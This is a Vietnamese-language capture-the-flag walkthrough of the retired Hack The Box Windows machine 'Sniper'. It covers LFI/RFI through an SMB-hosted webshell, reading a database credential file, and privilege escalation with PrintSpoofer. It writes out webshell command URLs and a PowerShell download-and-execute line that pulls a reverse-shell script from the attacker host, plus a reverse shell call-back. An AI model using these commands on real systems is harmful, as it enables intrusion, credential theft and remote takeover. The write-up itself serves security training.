# Sniper

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Medium
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap` → `LFI qua tham số ?lang= (/blog/)` → `RFI qua SMB Share (\\<Kali-IP>\SHARE\webshell.php)` → `Đọc db.php lấy mật khẩu user chris` → `Reverse Shell (Invoke-PowerShellTcp.ps1)` → `Privilege Escalation (PrintSpoofer / SeImpersonatePrivilege & file .chm trong C:\Docs\)` → `Administrator`

- **Link HTB:** [Sniper](https://app.hackthebox.com/machines/Sniper?sort_by=created_at&sort_type=desc)

---

# 1. Reconnaissance

## 1.1 Nmap & Kiểm tra dịch vụ

Quét cổng để xác định các dịch vụ TCP đang lắng nghe (Task 1: số cổng TCP dưới 1000 đang mở):

![step-01](images/step-01.png)

## 1.2 Kiểm tra ứng dụng Web & Tham số LFI

Phát hiện tham số `GET` tại `/blog/` dễ bị Local File Inclusion (LFI) — Task 2, cùng các thư mục `Blog` và `user`:

![step-02](images/step-02.png)

```text
Blog
user
```

![step-03](images/step-03.png)

Ghi chú về đường dẫn tệp Session của PHP trên Windows (Task 3): tên tệp Session luôn tuân theo cấu trúc `sess_[Session_ID]`:

```text
C:\Windows\Temp\sess_923nktm0vmmi12qrptls332t5o
```

Kiểm tra quy tắc ký tự `$` trong username (Task 4): `no`.

# 2. Initial Access

## 2.1 Khai thác RFI qua SMB Share & Lấy thông tin Chris

Thiết lập SMB share trên máy Kali chứa `webshell.php`:

![step-04](images/step-04.png)

![step-05](images/step-05.png)

Gọi file từ SMB share thông qua tham số `?lang=` để thực thi lệnh `cd` (Task 5 — xác định thư mục làm việc hiện tại của webserver là `C:\inetpub\wwwroot\blog`):

```text
view-source:http://10.129.229.6/blog/?lang=\\10.10.14.165\SHARE\webshell.php&cmd=cd

C:\inetpub\wwwroot\blog
```

Đọc tệp `..\user\db.php` để lấy mật khẩu của user `chris` (Task 6):

![step-06](images/step-06.png)

![step-07](images/step-07.png)

![step-08](images/step-08.png)

```text
view-source:http://10.129.229.6/blog/?lang=\\10.10.14.165\SHARE\webshell.php&cmd=type%20..\user\db.php
```

![step-09](images/step-09.png)

## 2.2 Reverse Shell & User Flag (Chris)

Thu thập user flag trên Desktop của `chris` (Task 7):

![step-10](images/step-10.png)

Chuẩn bị `Invoke-PowerShellTcp.ps1` trên máy Kali, thêm dòng kích hoạt ở cuối tệp để tự động chạy khi tải về:

![step-11](images/step-11.png)

```powershell
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.165 -Port 4444
```

Thực thi lệnh tải và chạy script qua webshell:

```text
http://10.129.229.6/blog/?lang=\\10.10.14.165\SHARE\webshell.php&cmd=powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.165:8000/Invoke-PowerShellTcp.ps1')"
```

![step-12](images/step-12.png)

# 3. Privilege Escalation

## 3.1 Ổn định Shell & Kiểm tra quyền hệ thống

Kiểm tra với `winPEAS` (không thấy vector nổi bật), sau đó ổn định shell và kiểm tra quyền token bằng `whoami /priv`:

![step-13](images/step-13.png)

![step-14](images/step-14.png)

```cmd
whoami /priv
```

![step-15](images/step-15.png)

Quyền `SeImpersonatePrivilege` đang ở trạng thái **`Enabled`** → có thể sử dụng `PrintSpoofer64.exe` (nhóm công cụ Potato cho Windows 64-bit):

![step-16](images/step-16.png)

![step-17](images/step-17.png)

Mở listener trên máy Kali và thực thi để nhận shell quyền cao:

![step-18](images/step-18.png)

![step-19](images/step-19.png)

![step-20](images/step-20.png)

## 3.2 Vector `.chm` trong `C:\Docs\` & Administrator Flag

Kiểm tra ghi chú của CEO về thư mục `C:\Docs\` và định dạng tài liệu `.chm` được user `Administrator` mở tự động (Task 8, Task 9, Task 10):

![step-21](images/step-21.png)

![step-22](images/step-22.png)

![step-23](images/step-23.png)

![step-24](images/step-24.png)

Thu thập root flag trên Desktop của `Administrator` (Task 11):

![step-25](images/step-25.png)

![step-26](images/step-26.png)
